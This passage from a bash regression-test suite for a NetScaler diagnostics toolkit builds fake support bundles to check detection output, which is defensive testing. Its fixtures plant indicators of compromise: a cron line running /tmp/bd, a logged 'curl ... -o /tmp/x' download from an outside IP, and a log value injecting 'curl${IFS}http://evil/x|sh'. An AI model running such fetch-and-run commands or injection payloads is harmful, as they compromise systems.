10.143.96.42 -> 10.248.65.32 - - [20/Oct/2026:17:24:45 +0000] [38038] "GET /nitro/v1/config/nsversion?format=json&sessionid=[FILTERED] HTTP/1.1" 401 101 "-" "CONSOLE_CLOUD_AGENT" "Time: 14837 microsecs"
10.201.100.253 -> 100.94.98.23 - - [01/Dec/2026:18:14:04 +0000] [97614] "GET /nitro/v1/config/nsconfig HTTP/1.1" 200 401 "-" "Mozilla/5.0 Chrome/154.0" "Time: 1200 microsecs"
EOF
    echo "Veriexec initialized cleanly" > "$NSSEC_CLEAN/var/nslog/signedexe.log"

    out_nsc_ok=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$NSSEC_CLEAN' && nssec" </dev/null 2>&1)

    # Counter-test: append real attacker cron chaining, weaponized curl->/tmp, and real external 401 probe
    echo '*/5 * * * * root curl http://localhost -o /dev/null; /tmp/bd' >> "$NSSEC_CLEAN/etc/crontab"
    echo 'Dec  2 20:00:00 ns bash[99]: root shell_command="curl -sk http://198.51.100.9/drop -o /tmp/x"' >> "$NSSEC_CLEAN/var/log/bash.log.1"
    echo '198.51.100.9 -> 10.248.65.32 - - [20/Oct/2026:18:00:00 +0000] [99] "GET /nitro/v1/config/nsconfig HTTP/1.1" 401 89 "-" "curl/8.0"' >> "$NSSEC_CLEAN/var/log/httpaccess.log.0"
    out_nsc_bad=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$NSSEC_CLEAN' && nssec" </dev/null 2>&1)

    if echo "$out_nsc_ok" | grep -q "NSSEC VERDICT: ALL CLEAR" && echo "$out_nsc_ok" | grep -q "Local System Users : poc-acme, pps-admin$" && echo "$out_nsc_ok" | grep -q "Superuser Bindings : pps-admin$" && ! echo "$out_nsc_ok" | grep -q "MGMT HTTP Notable Hits" && echo "$out_nsc_bad" | grep -q "SUSPICIOUS in etc/crontab" && echo "$out_nsc_bad" | grep -q "SUSPICIOUS SHELL CMDS" && echo "$out_nsc_bad" | grep -q "MGMT HTTP Notable Hits"; then
        echo "[PASS] [V35-NSSEC-PROD-FPS] Eliminated all 5 real-bundle nssec false positives (ALL CLEAR) while catching chained cron, curl -o /tmp & external 401."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V35-NSSEC-PROD-FPS] nssec production FP fix or positive IOC detection failed!"
        FAIL=$((FAIL + 1))
    fi


    # ========================================================================
    # PHASE 15: v3.6 ESCALATION FINGERPRINTS, GUARDS, GW/CVAD & SDX/CONSOLE
    # ========================================================================
    echo -e "\n=== [PHASE 15: v3.6 ESCALATION FINGERPRINTS (nsfp), GUARDS A1/A3, GW & SDX/ADM] ==="

    # Assert 68: ADC Mega-Fingerprint Bundle (B1-B6, B8, B12-B15, C6, gems) + Guards A1/A3 + scorecard dedup
    V36_ADC="$TMP_BASE/101980300/collector_P_10.91.1.10_29Dec2026_12_00"
    mkdir -p "$V36_ADC"/{nsconfig/ssl,shell,var/log,var/nslog}
    {
        echo "#NS14.1 Build 72.47"
        echo "set ns config -IPAddress 10.91.1.10 -netmask 255.255.255.0"
        echo 'add ssl certKey ck_empty -cert e.crt -key e.key ""'
        echo "add appflow collector af_r 10.91.9.9 -transport rest"
        _i=0
        while [ "$_i" -lt 25 ]; do
            echo "add analytics profile af_collector_rest_p${_i} -type tcp"
            _i=$((_i + 1))
        done
    } > "$V36_ADC/nsconfig/ns.conf"
    echo "server 10.91.1.254 iburst" > "$V36_ADC/nsconfig/ntp.conf"
    printf "/flash/nsconfig:\n-rw------- 1 root wheel 0 Dec 29 12:00 .nshostuuid\n-rw------- 1 root wheel 0 Dec 29 12:00 .F1.key\n" > "$V36_ADC/shell/ls_lRtrp_flash.out"
    printf "/var/netscaler/logon/LogonPoint:\n-rw-r--r-- 1 nobody nogroup 12345 Dec 29 12:00 a\n" > "$V36_ADC/shell/ls_lRtrp.out"
    echo "root 123 0.0 0.1 /usr/sbin/ntpd -c /etc/ntp.conf -g" > "$V36_ADC/shell/ps-aluxHwr.out"
    printf "No association ID's returned\nreftime=(no time)\n" > "$V36_ADC/shell/ntpq-npcrv.out"
    printf "exec: show aaa parameter\n  wafProtection: DEFAULT\n Done\nexec: show ns laslicense\n  DaysToExpiration: 12\n Done\n" > "$V36_ADC/shell/showcmds.txt"
    echo "Tue Dec 29 12:00:00 UTC 2026" > "$V36_ADC/shell/date.out"
    cat << 'EOF' > "$V36_ADC/var/log/ns.log"
Dec 29 11:00:01 ns CMD_EXECUTED : Command "start ns migration" - Status "Success"
Dec 29 11:00:02 ns ns_get_kek_fragments(): KEK creation failed
Dec 29 11:00:03 ns Limiting closed port RST response from 4820 to 199
Dec 29 11:00:04 ns platformLicensedThroughput = 1
Dec 29 11:00:05 ns LOGIN_FAILED User pitbossPPEunexpectedly diedNSPPE;curl${IFS}http://evil/x|sh - Client_ip 198.51.100.7
Dec 29 11:00:06 ns OAUTH: base64 decode of state failed, server did not echo proper state
Dec 29 11:00:07 ns APPFW_SCHEMA_VALUE_INCORRECT 10 0 : /logon/LogonPoint/index.html <blocked>
Dec 29 11:00:08 ns nscfe_licenseexp_timer_handler: License expired, Rebooting
Dec 29 11:00:09 ns AAATM: User bob is not authorized to access session created by aaa_other
Dec 29 11:00:10 ns TRAP_DROPPED portAllocFailed=5
Dec 29 11:00:11 ns nsconfigd exited on signal 11
Dec 29 11:00:12 ns nsnetsvc exited on signal 6
Dec 29 11:00:13 ns NSSYNC: Clear config failed
EOF
    cat << 'EOF' > "$V36_ADC/var/log/messages"
Dec 29 10:00:01 ns kernel: mcevf1: <Mellanox> on pci2
Dec 29 10:30:01 ns kernel: mcevf1: <Mellanox> on pci3
Dec 29 10:40:01 ns duplicate IP 10.91.1.99 detected
Dec 29 10:45:01 ns HA_STATE changed to STAYPRIMARY
Dec 29 11:00:05 ns LOGIN_FAILED User pitbossPPEunexpectedly diedNSPPE;curl${IFS}http://evil/x|sh
EOF
    cat << 'EOF' > "$V36_ADC/var/log/httpaccess.log"
10.91.1.50 -> 10.91.1.10 "GET /nitro/v1/config/filedownload/ns_sys_backup/big.tgz HTTP/1.1" 500 -
198.51.100.7 -> 10.91.1.10 "GET /INDEX:probe HTTP/1.1" 404 -
EOF
    printf "INFO: AWS HA type is PIP\nERROR: AuthFailure on DescribeInstances\nINFO: AWS HA type is ENI\n" > "$V36_ADC/var/log/cloud-ha-daemon.log"
    printf "Geom name: raid/r0\nscheme: MBR\nstate: CORRUPT\nmodified: false\nraid/r0  MBR  (425G)  [CORRUPT]\n" > "$V36_ADC/var/log/check_raid.log"

    out_fp36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_ADC' && nsfp" </dev/null 2>&1)
    out_tri36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_ADC' && nstriage -q" </dev/null 2>&1)
    sc36_sec=$(echo "$out_tri36" | awk '/\[EXECUTIVE SCORECARD\]/{f=1} f')
    sc36_tot=$(echo "$sc36_sec" | grep -cE "\[(CRITICAL|WARNING)\]" || true)
    sc36_uniq=$(echo "$sc36_sec" | grep -E "\[(CRITICAL|WARNING)\]" | sed 's/[[:space:]]*$//' | sort -u | wc -l | tr -d ' ')

    # Mixed raid/r0 (modified: false) + da0 (CORRUPT) must still alert on da0
    V36_RMIX="$TMP_BASE/101980301/collector_P_10.91.2.10_29Dec2026_12_00"
    mkdir -p "$V36_RMIX"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 73.58\nset ns config -IPAddress 10.91.2.10 -netmask 255.255.255.0\n" > "$V36_RMIX/nsconfig/ns.conf"
    printf "Geom name: raid/r0\nscheme: MBR\nstate: CORRUPT\nmodified: false\nGeom name: da0\nscheme: GPT\nstate: CORRUPT\nmodified: false\n" > "$V36_RMIX/var/log/check_raid.log"
    out_rmix36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_RMIX' && nstriage -q" </dev/null 2>&1)

    if echo "$out_fp36" | grep -q "B3-AF-LOOP" && echo "$out_fp36" | grep -q "B1-ZERO-KEY" && echo "$out_fp36" | grep -q "B12-EXFIL-A" && echo "$out_fp36" | grep -q "peak 4820/sec" && echo "$out_fp36" | grep -q "B4-AZURE-VF" && echo "$out_fp36" | grep -q "B5-AWS-HA" && echo "$out_fp36" | grep -q "B6-ISSU-NOSV" && echo "$out_fp36" | grep -q "B13-BKP-500" && echo "$out_fp36" | grep -q "B14-OAUTH-B64" && echo "$out_fp36" | grep -q "B15-WAF-EP" && echo "$out_fp36" | grep -q "C6-NTP-BLIND" && echo "$out_fp36" | grep -q "GEM-LAS-REBOOT" && echo "$out_fp36" | grep -q "GEM-MPRD-MGMT" && echo "$out_tri36" | grep -q "suppressed as benign geometry" && ! echo "$out_tri36" | grep -q "OS/Boot/RAID/Savecore/BLX-boot errors found" && ! echo "$out_tri36" | grep -q "Pitboss Watchdog Events" && echo "$out_tri36" | grep -q "NTP silent-blindness" && echo "$out_tri36" | grep -q "wafProtection: DEFAULT" && [ "$sc36_tot" -eq "$sc36_uniq" ] && echo "$out_rmix36" | grep -q "check_raid.log:7:state: CORRUPT"; then
        echo "[PASS] [V36-NSFP-ADC-GUARDS] nsfp caught B1-B15+C6+gems, _MSG_ONEPASS + Guards A1/A3 (incl. mixed raid/r0+da0) & scorecard dedup verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-NSFP-ADC-GUARDS] nsfp or Guard A1/A3 or scorecard dedup failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 69: v3.6 Gateway/CVAD escalations + benign Skip Code [143] isolation
    V36_GW="$TMP_BASE/101980302/collector_P_10.92.1.10_29Dec2026_12_00"
    V36_GWOK="$TMP_BASE/101980303/collector_P_10.92.2.10_29Dec2026_12_00"
    mkdir -p "$V36_GW"/{nsconfig/ssl,shell,var/log} "$V36_GWOK"/{nsconfig/ssl,shell,var/log}
    cat << 'EOF' > "$V36_GW/nsconfig/ns.conf"
#NS14.1 Build 72.47
set ns config -IPAddress 10.92.1.10 -netmask 255.255.255.0
add ns ip 10.92.1.11 255.255.255.0 -type SNIP
add ssl certKey gw_cert -cert gw.crt -key gw.key
link ssl certKey gw_cert ca_inter
add authentication authnProfile ap_nfac -authnVsName aaa_nfac
add vpn sessionAction sa_web -SSO ON -wihome "https://sf.corp.local/Citrix/StoreWeb" -ICAProxy ON
add vpn sessionPolicy sp_ref_only "HTTP.REQ.HEADER(\"Referer\").CONTAINS(\"Citrix\")" sa_web
add vpn vserver gw_nfac SSL 10.92.1.70 443 -authnProfile ap_nfac
bind vpn vserver gw_nfac -policy sp_ref_only -priority 100
bind vpn vserver gw_nfac -staServer "https://ddc1.corp.local"
bind ssl vserver gw_nfac -certkeyName gw_cert
EOF
    printf "exec: show vpn parameter\n  Backend DTLS 1.2: DISABLED\n Done\nexec: show vpn vserver\n1) gw_nfac (10.92.1.70:443) - SSL\n   STA Server: https://ddc1.corp.local (State: UP)\n Done\nexec: show ssl certKey\n1) Name: gw_cert\n   Status: Valid, Days to expiration: 250\n Done\n" > "$V36_GW/shell/showcmds.txt"
    cat << 'EOF' > "$V36_GW/var/log/ns.log"
Dec 29 12:00:01 ns OAUTH: base64 decode of state failed for client 198.51.100.5
Dec 29 12:00:02 ns SSLVPN LOGIN User alice - Client_ip 198.51.100.6
Dec 29 12:00:03 ns AAATM: User bob is not authorized to access session created by aaa_other
Dec 29 12:00:04 ns SSLVPN: Ica mode status is not okay for user bob
Dec 29 12:00:05 ns SSLVPN: Dropping Connection 198.51.100.6 for dht reconnect block
Dec 29 12:00:06 ns SSLVPN: Skip Code [143] analytics skip for ICA connection
EOF
    cat << 'EOF' > "$V36_GWOK/nsconfig/ns.conf"
#NS14.1 Build 73.58
set ns config -IPAddress 10.92.2.10 -netmask 255.255.255.0
add ns ip 10.92.2.11 255.255.255.0 -type SNIP
add ssl certKey gw_cert -cert gw.crt -key gw.key
link ssl certKey gw_cert ca_inter
add authentication authnProfile ap_ok -authnVsName aaa_ok
add vpn sessionAction sa_ok -SSO ON -wihome "https://sf.corp.local/Citrix/StoreWeb" -ICAProxy ON
add vpn sessionPolicy sp_ref "HTTP.REQ.HEADER(\"Referer\").CONTAINS(\"Citrix\")" sa_ok
add vpn sessionPolicy sp_catchall "true" sa_ok
add vpn vserver gw_ok SSL 10.92.2.70 443 -authnProfile ap_ok
bind vpn vserver gw_ok -policy sp_ref -priority 100
bind vpn vserver gw_ok -policy sp_catchall -priority 200
bind vpn vserver gw_ok -staServer "https://ddc1.corp.local"
bind ssl vserver gw_ok -certkeyName gw_cert
EOF
    printf "exec: show vpn parameter\n  Backend DTLS 1.2: ENABLED\n Done\nexec: show vpn vserver\n1) gw_ok (10.92.2.70:443) - SSL\n   STA Server: https://ddc1.corp.local (State: UP)\n Done\nexec: show ssl certKey\n1) Name: gw_cert\n   Status: Valid, Days to expiration: 250\n Done\n" > "$V36_GWOK/shell/showcmds.txt"
    printf "Dec 29 12:00:02 ns SSLVPN LOGIN User alice - Client_ip 198.51.100.6\nDec 29 12:00:06 ns SSLVPN: Skip Code [143] analytics skip for ICA connection error=0\n" > "$V36_GWOK/var/log/ns.log"

    out_gw36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_GW' && nsgw" </dev/null 2>&1)
    out_gwok36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_GWOK' && nsgw" </dev/null 2>&1)
    if echo "$out_gw36" | grep -q "Backend DTLS 1.2: DISABLED" && echo "$out_gw36" | grep -q "nFactor Session-Policy Gap" && echo "$out_gw36" | grep -q "OAuth State Interop" && echo "$out_gw36" | grep -q "SAML authnProfile Owner" && echo "$out_gw36" | grep -q "Ica mode status is not okay" && echo "$out_gw36" | grep -q "DHT Reconnect Drops: 1" && echo "$out_gwok36" | grep -q "NETSCALER GATEWAY SIDE: CLEAN" && echo "$out_gwok36" | grep -q "ICA/VDA/EDT Failure Lines: 0" && echo "$out_gwok36" | grep -q "benign analytics skip"; then
        echo "[PASS] [V36-NSGW-ESCALATION] nsgw caught DTLS 1.2, Referer-only gap, OAuth B64, SAML owner, DHT drops & isolated benign Skip Code [143]."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-NSGW-ESCALATION] v3.6 nsgw escalation checks or Skip Code [143] isolation failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 70: SDX & ADM MPS escalations (svm.conf, New THPT Limit: 1, OOS Sig A/B, action=force_stop, port-80 deadlock, 1125, asset delivery) + nsdeep cache
    V36_SDX="$TMP_BASE/101980304/SDX_10.93.1.5_29Dec2026"
    V36_SVM="$V36_SDX/Management_Service_10.93.1.5"
    mkdir -p "$V36_SVM"/{var/mps/log,var/mps/mpsdb,shell,mps}
    echo "14.1-66.62" > "$V36_SVM/mps/version.conf"
    echo "SVM init" > "$V36_SVM/var/mps/log/initsvm.log"
    echo "ifconfi xn0 inet 10.93.1.5 netmask 255.255.255.0" > "$V36_SVM/var/mps/svm.conf"
    echo "Dec 29 12:00:01 svm New THPT Limit: 1 for VPX 10.93.1.10" > "$V36_SVM/var/mps/log/mps_config.log"
    printf "Dec 29 12:01:00 svm VPX 10.93.1.10 OOS Reason: Auth failed\nDec 29 12:01:05 svm VPX 10.93.1.11 OOS Reason: Failed 127.0.0.1, 5555\n" > "$V36_SVM/var/mps/log/mps_inventory.log"
    echo "Dec 29 12:02:00 svm POST /nitro/v1/config/ns/10.93.1.10?action=force_stop" > "$V36_SVM/var/mps/log/mps_service.log"

    V36_ADM="$TMP_BASE/101980305/NetScaler_Console_10.94.1.5.mps"
    mkdir -p "$V36_ADM"/{var/mps/log,var/mps/asset_delivery,mps}
    echo "14.1-66.62" > "$V36_ADM/mps/version.conf"
    echo "-- schema" > "$V36_ADM/var/mps/adm_db_schema_dump.sql"
    echo '{"enabled": false, "assets": [{"name": "cve_pack", "enabled": false}]}' > "$V36_ADM/var/mps/asset_delivery/NSConsoleAssetDelivery.json"
    echo 'http://10.94.1.10:80/nitro/v1/config/nslicense system unlicensed {"errorcode": 1125}' > "$V36_ADM/var/mps/log/mps_config.log"

    out_s36_h=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_SDX' && mpshealth" </dev/null 2>&1)
    out_s36_l=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_SDX' && mpslic" </dev/null 2>&1)
    out_s36_i=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_SDX' && mpsinv" </dev/null 2>&1)
    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_SDX' && nsdeep -q" </dev/null >/dev/null 2>&1
    s36_01=$(find "$TMP_BASE/101980304/101980304_triage" -name "*01_nstriage_report.txt" 2>/dev/null | head -n 1)
    s36_03=$(find "$TMP_BASE/101980304/101980304_triage" -name "*03_system_inventory.txt" 2>/dev/null | head -n 1)
    out_a36_h=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_ADM' && mpshealth" </dev/null 2>&1)
    out_a36_l=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_ADM' && mpslic" </dev/null 2>&1)

    if echo "$out_s36_h" | grep -q "Factory var/mps/svm.conf defect" && echo "$out_s36_l" | grep -q "1-Mbps Throttle" && echo "$out_s36_i" | grep -q "Signature A (Real VPX OOS)=1 | Signature B (Fake/SVM-Localhost 127.0.0.1:5555 OOS)=1" && echo "$out_s36_i" | grep -q "action=force_stop" && [ -s "$s36_01" ] && [ -s "$s36_03" ] && grep -q "B7-SVM-CONF" "$s36_01" && grep -q "B9-OOS-B" "$s36_03" && grep -q "KNOWN ESCALATION FINGERPRINTS (nsfp)" "$s36_03" && echo "$out_a36_h" | grep -q "Evergreen Asset Delivery DISABLED" && echo "$out_a36_l" | grep -q "Console Port-80 NITRO Licence Deadlock" && echo "$out_a36_l" | grep -q "errorcode 1125"; then
        echo "[PASS] [V36-SDX-ADM-MPS] SDX svm.conf/1-Mbps/OOS Sig A+B/force_stop, nsdeep cache & ADM port-80/1125/evergreen checks passed."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-SDX-ADM-MPS] SDX/ADM escalation checks or nsdeep nsfp cache failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 71: nsfp negative controls (clean ADC, PORT-ALLOC-EXCEED info-only, ISSU+syncvlan OK, BACKUP_FULL dedup) + mid-session revoke gate
    V36_CLN="$TMP_BASE/101980306/collector_P_10.95.1.10_29Dec2026_12_00"
    mkdir -p "$V36_CLN"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 73.58\nset ns config -IPAddress 10.95.1.10 -netmask 255.255.255.0\nset ha node -syncvlan 40\n" > "$V36_CLN/nsconfig/ns.conf"
    printf 'Dec 29 12:00:00 ns SSLVPN LOGIN User alice\nDec 29 12:00:01 ns CMD_EXECUTED : Command "start ns migration" - Status "Success"\n' > "$V36_CLN/var/log/ns.log"
    out_cln36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_CLN' && nsfp" </dev/null 2>&1)

    V36_PA="$TMP_BASE/101980307/collector_P_10.95.2.10_29Dec2026_12_00"
    mkdir -p "$V36_PA"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 73.58\nset ns config -IPAddress 10.95.2.10 -netmask 255.255.255.0\n" > "$V36_PA/nsconfig/ns.conf"
    echo "Dec 29 12:00:00 ns PORT-ALLOC-EXCEED portAllocExceed=12" > "$V36_PA/var/log/ns.log"
    out_pa36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_PA' && nsfp" </dev/null 2>&1)

    V36_BK="$TMP_BASE/101980308/backup_full_10.95.3.10"
    mkdir -p "$V36_BK/nsconfig"/{ssl,license}
    echo "backupfull,2,Dec 29 2026" > "$V36_BK/nsbackup.txt"
    printf '#NS14.1 Build 73.58\nadd ssl certKey ck_e -cert e.crt -key e.key ""\n' > "$V36_BK/nsconfig/ns.conf"
    : > "$V36_BK/nsconfig/.nshostuuid"
    out_bk36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_BK' && nstriage -q" </dev/null 2>&1)

    bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsaccess allow fptester 24h" </dev/null >/dev/null 2>&1
    out_fp_rev=$(bash +m -i -c "_NS_TEST_SIMULATE_USER=fptester _NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_CLN' && rm -f '$TK_ISO/.access_allow'; nsfp" </dev/null 2>&1)
    if echo "$out_cln36" | grep -q "\[ALL CLEAR\]" && echo "$out_pa36" | grep -q "\[INFO\].*\[GEM-PA-EXCEED\]" && ! echo "$out_pa36" | grep -q "GEM-PORTALLOC" && echo "$out_bk36" | grep -q "B1-ZERO-KEY" && echo "$out_fp_rev" | grep -q "ACCESS DENIED"; then
        echo "[PASS] [V36-NSFP-NEG-GATE] Clean ADC ALL CLEAR, PORT-ALLOC-EXCEED info-only, syncvlan B6 suppress, BACKUP_FULL B1 & nsfp access gate OK."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-NSFP-NEG-GATE] nsfp negative controls or access gate failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 72: v3.6 Help, Version, Hygiene & FreeBSD awk portability across ALL modules
    out_u36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsusage triage" </dev/null 2>&1)
    out_h36=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; nsfp -h" </dev/null 2>&1)
    hyg_bad=0
    for mf in "$TARGET_DIR/load_toolkit.sh" "$TARGET_DIR"/[0-9][0-9]_*.sh; do
        [ -f "$mf" ] || continue
        if grep -qiE "(NSHELP-|NSPLAT-|NSNET-|NSBASE-|NSUI-|NSSSL-|GOPHDX-|TSK0[0-9]|BUG0[0-9]|citrite\.net|atlassian\.net)" "$mf" 2>/dev/null; then
            echo "       [HYGIENE] Internal reference leaked in ${mf##*/}"
            hyg_bad=1
        fi
    done
    if echo "$out_u36" | grep -q "v3.6-modular" && echo "$out_u36" | grep -q "nsfp \[--scorecard\]" && echo "$out_h36" | grep -q "Usage: nsfp \[--scorecard\]" && [ "$hyg_bad" -eq 0 ]; then
        echo "[PASS] [V36-HELP-LOADER-HYGIENE] nsusage/nsfp -h report v3.6-modular & all modules passed public-repo hygiene check."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-HELP-LOADER-HYGIENE] Help version, nsfp docs, or public-repo hygiene failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 73: v3.6-v6 nsaudit active/bypassed/disabled/unbound classic & SAML classification, \" escaped quotes & mode-scoped summary
    V36_AUD="$TMP_BASE/101980309/collector_P_10.90.32.154_23Dec2026_15_37"
    mkdir -p "$V36_AUD"/{nsconfig,shell}
    cat << 'EOF' > "$V36_AUD/nsconfig/ns.conf"
#NS14.1 Build 73.37
set ns config -IPAddress 10.90.32.154 -netmask 255.255.255.0
add service svc_u 10.90.1.5 HTTP 80 -usip YES
add audit syslogAction sy_act 10.90.10.146 -serverPort 10091 -logLevel ALL -userDefinedAuditlog YES
add audit syslogPolicy SY_CL ns_true sy_act
add authentication ldapAction ld_srv -serverIP 10.90.10.90 -serverPort 636 -ldapBindDn "CN=ADC\\, Ser,DC=corp" -secType SSL
add authentication ldapPolicy GW_LD_CL NS_TRUE ld_srv
add authentication samlAction SA_ORPH -samlIdPCertName IDP -samlRedirectUrl "https://idp.example/adfs"
add authentication samlAction SA_ACT -samlIdPCertName IDP -samlRedirectUrl "https://idp.example/adfs2"
add authentication samlAction SA_DIS -samlIdPCertName IDP -samlRedirectUrl "https://idp.example/adfs3"
add authentication samlAction SA_OK -samlIdPCertName IDP -samlSigningCertName sc1 -samlRedirectUrl "https://idp.example/ok" -relaystateRule "AAA.LOGIN.RELAYSTATE.EQ(\"https://gw.example/\") || (AAA.LOGIN.RELAYSTATE.LENGTH.EQ(0) && HTTP.REQ.HOSTNAME.EQ(\"gw.example\"))"
add authentication samlPolicy SP_CL_ORPH NS_TRUE SA_ORPH
add authentication Policy P_ACT -rule true -action SA_ACT
add authentication Policy P_DIS -rule true -action SA_DIS
add authentication Policy P_OK -rule true -action SA_OK
add authentication policylabel pl_act -loginSchema LSCHEMA_INT
bind authentication policylabel pl_act -policyName P_ACT -priority 100 -gotoPriorityExpression END
add authentication vserver aaa_act SSL 0.0.0.0 0
bind authentication vserver aaa_act -policy P_OK -priority 100 -nextFactor pl_act
add authentication vserver aaa_dis SSL 0.0.0.0 0
bind authentication vserver aaa_dis -policy P_DIS -priority 100 -gotoPriorityExpression END
add authentication authnProfile ap_act -authnVsName aaa_act
add authentication authnProfile ap_dis -authnVsName aaa_dis
add vpn vserver gw_up SSL 192.0.2.10 443 -authnProfile ap_act
add vpn vserver gw_dn SSL 192.0.2.11 443 -state DISABLED -authnProfile ap_dis
bind system global SY_CL -priority 100
bind vpn global -policyName GW_LD_CL -priority 100
EOF
    out_a73_upg=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_AUD' && nsaudit --upgrade" </dev/null 2>&1)
    out_a73_aaa=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V36_AUD' && nsaudit --aaa" </dev/null 2>&1)
    if echo "$out_a73_upg" | grep -q "active/bound: 1 | bypassed: 1 | unbound/orphaned: 1" && echo "$out_a73_upg" | grep -q "\[ACTIVE: system global\].*SY_CL" && echo "$out_a73_upg" | grep -q "\[BYPASSED: vpn global (bypassed by -authnProfile)\].*GW_LD_CL" && echo "$out_a73_upg" | grep -q "\[UNBOUND/ORPHANED\].*SP_CL_ORPH" && ! echo "$out_a73_upg" | grep -q "USIP enabled" && ! echo "$out_a73_upg" | grep -q "relaystateRule" && echo "$out_a73_upg" | grep -q "scoped to --upgrade only" && echo "$out_a73_aaa" | grep -q "SA_ACT \[ACTIVE: label:pl_act via P_ACT\]" && echo "$out_a73_aaa" | grep -q "SA_DIS \[DISABLED VS:" && echo "$out_a73_aaa" | grep -q "SA_ORPH \[UNBOUND/ORPHANED:" && ! echo "$out_a73_aaa" | grep -q "SA_OK" && ! echo "$out_a73_aaa" | grep -q "Upgrade Blocker:" && ! echo "$out_a73_aaa" | grep -q "USIP enabled"; then
        echo "[PASS] [V36-NSAUDIT-CLASSIFY-SCOPE] nsaudit split active/bypassed/disabled/unbound classic & SAML (incl. nFactor label & \\\" escape) and scoped --upgrade/--aaa summaries."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [V36-NSAUDIT-CLASSIFY-SCOPE] nsaudit active/bypassed/unbound classification or mode-scoped summary failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 74: v3.6-v7 code-review fixes (real B11 assets_package + ui_visible, nsperf archive skip, nsredact -passcrypt/-tacacsSecret,
    #            nsaccess literal dot-username match, nsreset -p IPv6 & desc sort, CTX214033 NSVLAN scope, mpstelem/mpsinv --meta, nsusage admin)
    V37_ADM="$TMP_BASE/101980310/NetScaler_Console_10.96.1.5.mps"
    mkdir -p "$V37_ADM"/{var/mps/log,var/mps/asset_delivery/assets_package/assets,mps}
    echo "14.1-74.34" > "$V37_ADM/mps/version.conf"
    echo "-- schema" > "$V37_ADM/var/mps/adm_db_schema_dump.sql"
    echo '{"tabs": [{"name": "evergreen_tab", "ui_visible": false}]}' > "$V37_ADM/var/mps/asset_delivery/assets_package/assets/NSConsoleAssetDelivery.json"
    echo "Dec 30 12:00:00 ERROR raw_tail_should_skip_in_meta" > "$V37_ADM/var/mps/log/nstelemetry.log"
    printf "Dec 30 12:00:00 ERROR raw_inv_tail_skip\nDec 30 12:01:00 svm VPX 10.96.1.10 OOS Reason: Auth failed\n" > "$V37_ADM/var/mps/log/mps_inventory.log"
    echo "Dec 30 12:02:00 svm POST /nitro/v1/config/ns/10.96.1.10?action=force_stop" > "$V37_ADM/var/mps/log/mps_service.log"
    out_37_mh=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V37_ADM' && mpshealth" </dev/null 2>&1)
    out_37_fp=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V37_ADM' && nsfp" </dev/null 2>&1)
    out_37_tm=$(bash +m -i -c "_NS_QUIET_LOAD=1 source '$TK_ISO/load_toolkit.sh' >/dev/null 2>&1; cd '$V37_ADM' && mpstelem --meta" </dev/null 2>&1)
